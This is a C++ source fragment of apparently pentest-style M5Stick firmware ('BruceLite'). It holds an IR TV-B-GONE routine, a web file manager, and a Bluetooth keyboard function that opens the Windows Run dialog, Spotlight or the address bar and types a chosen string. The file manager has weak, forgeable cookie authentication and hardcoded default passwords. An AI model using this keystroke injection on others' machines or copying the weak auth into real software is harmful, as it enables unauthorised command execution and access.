    uint32_t encoded = irsend.encodeSharp(device, command);
    Serial.printf("SHARP: fallback encode device=0x%02x cmd=0x%02x -> 0x%08x\n", device, command, encoded);
    irsend.sendSharpRaw(encoded);
  } else if (type != UNKNOWN) {
    irsend.send(type, code, bits);
  }
  confirmationEndTime = millis() + 300;
}

// Universal file sending is implemented in the self-contained TV-B-GONE
// module (`tvbgone.cpp`). Use that implementation instead of duplicating it.

void fireAll() {
  for(int i=0; i<totalCmds; i++) {
    M5.update();
    if(M5.Axp.GetBtnPress() == 2) return; 

    canvas.fillSprite(currentBg);
    canvas.fillRect(0, 0, 240, 26, currentTheme);
    canvas.setTextColor(BLACK); canvas.setTextSize(2);
    canvas.drawString("TV-B-GONE", 5, 5);
    canvas.drawRect(20, 60, 200, 20, currentTheme);
    int width = map(i, 0, totalCmds, 0, 196);
    canvas.fillRect(22, 62, width, 16, currentTheme);
    canvas.setTextColor(currentTheme); canvas.setTextSize(2);
    canvas.drawCentreString(irCommands[i].name, 120, 90, 1);
    canvas.pushSprite(0,0); 
    
    decode_type_t type = getProtocolType(irCommands[i].proto);
      if (type == SHARP) {
        uint64_t code = irCommands[i].code;
        int bits = irCommands[i].bits;
        Serial.printf("SHARP: sending raw 0x%llx (%d bits)\n", (unsigned long long)code, bits);
        irsend.sendSharpRaw(code, bits);
        delay(50);
        uint8_t device = (code >> 8) & 0xFF;
        uint8_t command = code & 0xFF;
        uint32_t encoded = irsend.encodeSharp(device, command);
        Serial.printf("SHARP: fallback encode device=0x%02x cmd=0x%02x -> 0x%08x\n", device, command, encoded);
        irsend.sendSharpRaw(encoded);
      } else if (type != UNKNOWN) {
        irsend.send(type, irCommands[i].code, irCommands[i].bits);
      }
    delay(150); 
  }
}

void renderListMenu() {
  canvas.fillSprite(currentBg); 
  String title = "MENU";
  if(currentState == FILE_BROWSER) title = "FILES";
  else if(currentState == REMOTE_CONTROL) { title = currentFileName; title.replace(".txt", ""); }
  else if(currentState == PLACEHOLDER) title = "INFO";
  drawStatusBar(title);
  int itemH = 27; int listTop = 26; 
  int count = 0;
  if (currentState == FILE_BROWSER) count = totalFiles;
  else if (currentState == REMOTE_CONTROL) count = totalCmds;
    if (currentState == PLACEHOLDER) {
      canvas.setTextColor(currentTheme); canvas.setTextSize(2);
      canvas.drawCentreString("Coming Soon", 120, 60, 1);
  } else {
      for(int i=0; i<4; i++) {
         int idx = scrollOffset + i; if(idx >= count) break;
        if(idx == selectedIndex) {
          canvas.fillRect(0, listTop + (i*itemH), 235, itemH, currentTheme); 
          canvas.setTextColor(BLACK, currentTheme); 
        } else { canvas.setTextColor(currentTheme, BLACK); }
         String txt = "";
         if(currentState == FILE_BROWSER) txt = fileList[idx];
         else if(currentState == REMOTE_CONTROL) txt = irCommands[idx].name;
         canvas.drawString(txt, 10, listTop + (i*itemH) + 5);
      }
      if (count > 4) {
        int scrollHeight = 109; int barHeight = (scrollHeight / count) * 4; if (barHeight < 10) barHeight = 10; 
        int barPos = (scrollOffset * scrollHeight) / count;
        canvas.fillRect(236, listTop, 4, scrollHeight, currentDark); 
        canvas.fillRect(236, listTop + barPos, 4, barHeight, currentTheme);
      }
  }
  if (millis() < confirmationEndTime) {
    canvas.fillRect(40, 50, 160, 40, currentTheme);
    canvas.drawRect(40, 50, 160, 40, WHITE);
    canvas.setTextColor(BLACK); canvas.setTextSize(2);
    canvas.drawCentreString("SENT", 120, 62, 1);
  }
  canvas.pushSprite(0,0);
}

void drawStatusBar(String title) {
  canvas.fillRect(0, 0, 240, 26, currentTheme);
  canvas.setTextColor(BLACK, currentTheme); canvas.setTextSize(2);
  canvas.drawString(title, 5, 5);
  drawBattery(190, 5);
}

void drawBattery(int x, int y) {
  float v = M5.Axp.GetBatVoltage();
  int pct = (int)((v - 3.2) / (4.1 - 3.2) * 100.0);
  if(pct>100) pct=100; if(pct<0) pct=0;
  canvas.setTextSize(2); canvas.setTextColor(BLACK, currentTheme);
  // Draw bluetooth icon if any BLE connection exists
  bool bt = (bleKeyboard.isConnected() || bleMedia.isConnected());
  if (bt) {
    int bx = x - 20; int by = y + 2;
    // Draw 8x10 Bluetooth bitmap
    for (int row = 0; row < 10; row++) {
      for (int col = 0; col < 8; col++) {
        if (btIcon[row] & (1 << (7 - col))) {
          canvas.drawPixel(bx + col, by + row, WHITE);
        }
      }
    }
  }
  canvas.drawRightString(String(pct)+"%", 235, y, 1);
}

void renderClock() {
  canvas.fillSprite(BLACK);
  M5.Rtc.GetTime(&RTC_TimeStruct);
  canvas.setTextColor(currentTheme, BLACK); canvas.setTextSize(6);
  String h = (RTC_TimeStruct.Hours < 10 ? "0" : "") + String(RTC_TimeStruct.Hours);
  String m = (RTC_TimeStruct.Minutes < 10 ? "0" : "") + String(RTC_TimeStruct.Minutes);
  canvas.drawCentreString(h + ":" + m, 120, 30, 1);
  float v = M5.Axp.GetBatVoltage();
  int pct = (int)((v - 3.2) / (4.1 - 3.2) * 100.0);
  canvas.setTextSize(2);
  canvas.drawCentreString("BAT: " + String(pct) + "%", 120, 95, 1);
  canvas.pushSprite(0,0);
}

void handleSerialCommands() {
  if (Serial.available() > 0) {
    String cmd = Serial.readStringUntil('\n'); cmd.trim();
    if (cmd.startsWith("UPLOAD")) {
      currentState = UPLOADING;
      String fileName = "/" + cmd.substring(7, cmd.indexOf(' ', 7));
      int fileSize = cmd.substring(cmd.lastIndexOf(' ') + 1).toInt();
      canvas.fillSprite(currentTheme); canvas.setTextColor(BLACK); canvas.setTextSize(2);
      canvas.drawString("RX DATA...", 10, 50); canvas.drawString(fileName, 10, 80); canvas.pushSprite(0,0);
      if (LittleFS.exists(fileName)) LittleFS.remove(fileName);
      File f = LittleFS.open(fileName, "w");
      if (f) {
        Serial.println("READY"); int totalRead = 0; unsigned long t = millis();
        while (totalRead < fileSize && millis() - t < 10000) {
          if (Serial.available()) { f.write(Serial.read()); totalRead++; t = millis(); }
        }
        f.close(); Serial.println("DONE"); currentState = MAIN_MENU;
      }
    }
  }
}

void startWiFi() {
  currentState = WIFI_MODE;
  WiFi.mode(WIFI_AP);
  WiFi.softAPConfig(apIP, apIP, IPAddress(255, 255, 255, 0));
  WiFi.softAP("BruceLite", "12345678");
  dnsServer.start(DNS_PORT, "cool.shit", apIP);
  
  server.on("/", HTTP_GET, []() {
    String html = "<html><head><style>body{background:#000;color:#07E000;font-family:Courier New,monospace;text-align:center;margin:20px;}h1{border-bottom:2px solid #07E000;display:inline-block;padding:10px;} .box{background:#111;border:1px solid #07E000;padding:12px;display:inline-block;border-radius:8px;margin:8px;} a{color:#07E000;} table{color:#07E000;margin:0 auto;} td{padding:6px;} input,select{padding:6px;margin:4px;} </style></head><body>";
    html += "<h1>BruceLite File Manager</h1>";
    html += "<div class='box'><h3>Upload File</h3>";
    html += "<form method='POST' action='/upload' enctype='multipart/form-data'><input type='file' name='file'><br><input type='submit' value='Upload'></form></div>";

    html += "<div class='box'><h3>Create Rapid Fire Config</h3>";
    html += "<form method='POST' action='/create_rapid'>";
    html += "CHAR: <input name='char' value='a' size='2'> REPEATS: <input name='repeats' value='20' size='4'> GAP_MS: <input name='gap' value='50' size='4'><br>";
    html += "OS: <select name='os'><option>WINDOWS</option><option>MAC</option><option>CHROME</option></select> URL: <input name='url' size='30' placeholder='optional'><br>";
    html += "<input type='submit' value='Create Rapid Fire'></form></div>";

    html += "<div class='box'><h3>Theme Color Picker</h3>";
    html += "<form method='POST' action='/set_theme'>";
    html += "Pick Color: <input type='color' name='color' value='#00ff00'><br>";
    html += "<input type='submit' value='Set Theme Color'></form></div>";

    html += "<div class='box'><h3>Files on LittleFS</h3>";
    html += "<table><tr><th>File</th><th>Actions</th></tr>";
    File root = LittleFS.open("/");
    File file = root.openNextFile();
    while (file) {
      if (!file.isDirectory()) {
        String fname = String(file.name());
        if (fname.startsWith("/")) fname = fname.substring(1);
        html += "<tr><td>" + fname + "</td>";
        html += "<td><a href='/view?file=" + fname + "' target='_blank'>View</a> ";
        html += "<a href='/delete?file=" + fname + "'>Delete</a></td></tr>";
      }
      file = root.openNextFile();
    }
    root.close();
    html += "</table></div>";
    html += "</body></html>";
    server.send(200, "text/html", html);
  });

  server.on("/upload", HTTP_POST, []() { server.send(200, "text/plain", "File Uploaded!"); }, handleFileUpload);

  server.on("/view", HTTP_GET, []() {
    String fname = server.arg("file");
    if (!fname.startsWith("/")) fname = "/" + fname;
    if (!LittleFS.exists(fname)) { server.send(404, "text/plain", "Not found"); return; }
    File f = LittleFS.open(fname, "r");
    String content = f.readString(); f.close();
    server.send(200, "text/plain", content);
  });

  server.on("/delete", HTTP_GET, []() {
    String fname = server.arg("file");
    if (!fname.startsWith("/")) fname = "/" + fname;
    if (LittleFS.exists(fname)) LittleFS.remove(fname);
    server.sendHeader("Location", "/");
    server.send(303, "text/plain", "");
  });

  server.on("/create_rapid", HTTP_POST, []() {
    String ch = server.arg("char");
    String repeats = server.arg("repeats");
    String gap = server.arg("gap");
    String os = server.arg("os");
    String url = server.arg("url");
    File f = LittleFS.open("/rapid_fire.cfg", "w");
    if (f) {
      f.printf("CHAR=%s\nREPEATS=%s\nGAP_MS=%s\nOS=%s\nOPEN_URL=%s\n", ch.c_str(), repeats.c_str(), gap.c_str(), os.c_str(), url.c_str());
      f.close();
    }
    server.sendHeader("Location", "/");
    server.send(303, "text/plain", "");
  });

  server.on("/set_theme", HTTP_POST, []() {
    String hexColor = server.arg("color");
    if (hexColor.startsWith("#")) hexColor = hexColor.substring(1);
    unsigned long rgb24 = strtoul(hexColor.c_str(), NULL, 16);
    uint8_t r = (rgb24 >> 16) & 0xFF;
    uint8_t g = (rgb24 >> 8) & 0xFF;
    uint8_t b = rgb24 & 0xFF;
    // Convert RGB888 to RGB565
    uint16_t r5 = (r >> 3) & 0x1F;
    uint16_t g6 = (g >> 2) & 0x3F;
    uint16_t b5 = (b >> 3) & 0x1F;
    currentTheme = (r5 << 11) | (g6 << 5) | b5;
    currentText = currentTheme;
    // derive dark
    uint8_t rd = max(0, r5 - 3);
    uint8_t gd = max(0, g6 - 6);
    uint8_t bd = max(0, b5 - 3);
    currentDark = (rd << 11) | (gd << 5) | bd;
    saveTheme();
    server.sendHeader("Location", "/");
    server.send(303, "text/plain", "");
  });

  server.begin();
}

void stopWiFi() {
  server.stop();
  dnsServer.stop();
  WiFi.softAPdisconnect(true);
}

void renderWiFi() {
  canvas.fillSprite(currentBg);
  drawStatusBar("WIFI SERVER");

  canvas.setTextColor(WHITE);
  canvas.setTextSize(2);
  canvas.drawCentreString("SSID: BruceLite", 120, 40, 1);
  
  canvas.setTextColor(currentTheme);
  canvas.drawCentreString("URL: cool.shit", 120, 80, 1);
  
  canvas.setTextSize(1);
  canvas.setTextColor(LIGHTGREY);
  canvas.drawCentreString("Press Power to Stop", 120, 115, 1);
  
  canvas.pushSprite(0,0);
}

// Read a simple key=value config from LittleFS and return value or default
String cfg_get_string(const String &path, const String &key, const String &def="") {
  if (!LittleFS.exists(path)) return def;
  File f = LittleFS.open(path, "r");
  if (!f) return def;
  while (f.available()) {
    String line = f.readStringUntil('\n');
    line.trim();
    if (line.length() == 0) continue;
    if (line.startsWith("#")) continue;
    int p = line.indexOf('=');
    if (p <= 0) continue;
    String k = line.substring(0, p); k.trim(); k.toUpperCase();
    String v = line.substring(p+1); v.trim();
    if (k == key) { f.close(); return v; }
  }
  f.close();
  return def;
}

int cfg_get_int(const String &path, const String &key, int def=0) {
  String v = cfg_get_string(path, key, "");
  if (v.length() == 0) return def;
  return v.toInt();
}

// Open a URL using key sequences appropriate for the OS: WINDOWS, MAC, CHROME
void openUrlForOs(const String &os, const String &url) {
  if (!bleKeyboard.isConnected()) return;
  String u = url;
  if (u.length() == 0) return;
  String up = os; up.toUpperCase();
  if (up == "MAC") {
    // Spotlight: CMD+SPACE, type URL, Enter
    bleKeyboard.press(KEY_LEFT_GUI); bleKeyboard.press(' '); delay(100);
    bleKeyboard.releaseAll(); delay(200);
    bleKeyboard.print(u);
    bleKeyboard.press(KEY_RETURN); delay(100);
    bleKeyboard.releaseAll();
  } else if (up == "CHROME" || up == "CHROMEOS") {
    // ChromeOS: focus address bar with CTRL+L, type URL, Enter
    bleKeyboard.press(KEY_LEFT_CTRL); bleKeyboard.press('l'); delay(50);
    bleKeyboard.releaseAll(); delay(150);
    bleKeyboard.print(u);
    bleKeyboard.press(KEY_RETURN); delay(100);
    bleKeyboard.releaseAll();
  } else {
    // Default to WINDOWS behavior: GUI+R (Run dialog), type URL, Enter
    bleKeyboard.press(KEY_LEFT_GUI); bleKeyboard.press('r'); delay(100);
    bleKeyboard.releaseAll(); delay(200);
    bleKeyboard.print(u);
    bleKeyboard.press(KEY_RETURN); delay(100);
    bleKeyboard.releaseAll();
  }
}

// --- TOAST NOTIFICATION SYSTEM ---
void showToast(String msg) {
  toastMessage = msg;
  toastEndTime = millis() + 2000; // 2 seconds
}

void drawToast() {
  if (millis() < toastEndTime && toastMessage.length() > 0) {
    int w = 160; int h = 24;
    int x = (240 - w) / 2; int y = 105;
    canvas.fillRoundRect(x, y, w, h, 6, currentTheme);
    canvas.drawRoundRect(x, y, w, h, 6, WHITE);
    canvas.setTextSize(1); canvas.setTextColor(BLACK, currentTheme);
    canvas.drawCentreString(toastMessage, 120, y + 8, 1);
  }
}

// --- THEME LOAD/SAVE ---
void loadTheme() {
  if (!LittleFS.begin(true)) return;
  if (LittleFS.exists(THEME_FILE)) {
    File f = LittleFS.open(THEME_FILE, "r");
    if (f) {
      String s = f.readString(); s.trim();
      unsigned long v = strtoul(s.c_str(), NULL, 16);
      if (v != 0) {
        currentTheme = (uint16_t)v;
        currentText = currentTheme;
        // derive dark by shifting down brightness a little
        uint8_t r = (currentTheme >> 11) & 0x1F;
        uint8_t g = (currentTheme >> 5) & 0x3F;
        uint8_t b = currentTheme & 0x1F;
        r = max(0, r - 3);
        g = max(0, g - 6);
        b = max(0, b - 3);
        currentDark = (r << 11) | (g << 5) | b;
      }
      f.close();
    }
  }
}

void saveTheme() {
  File f = LittleFS.open(THEME_FILE, "w");
  if (f) { char buf[8]; sprintf(buf, "%04x", currentTheme); f.print(String(buf)); f.close(); }
}

// Simple web UI authentication helpers
String readWebPassword() {
  if (!LittleFS.exists("/webpass.txt")) return String("bruce");
  File f = LittleFS.open("/webpass.txt", "r");
  if (!f) return String("bruce");
  String p = f.readStringUntil('\n'); p.trim(); f.close();
  if (p.length() == 0) return String("bruce");
  return p;
}

void setWebPassword(const String &pw) {
  File f = LittleFS.open("/webpass.txt", "w");
  if (f) { f.print(pw); f.close(); }
}

bool isAuthenticated() {
  // If no password file exists, allow access (open mode)
  if (!LittleFS.exists("/webpass.txt")) return true;
  if (!server.hasHeader("Cookie")) return false;
  String cookie = server.header("Cookie");
  if (cookie.indexOf("BRUCE_AUTH=1") >= 0) return true;
  return false;
}
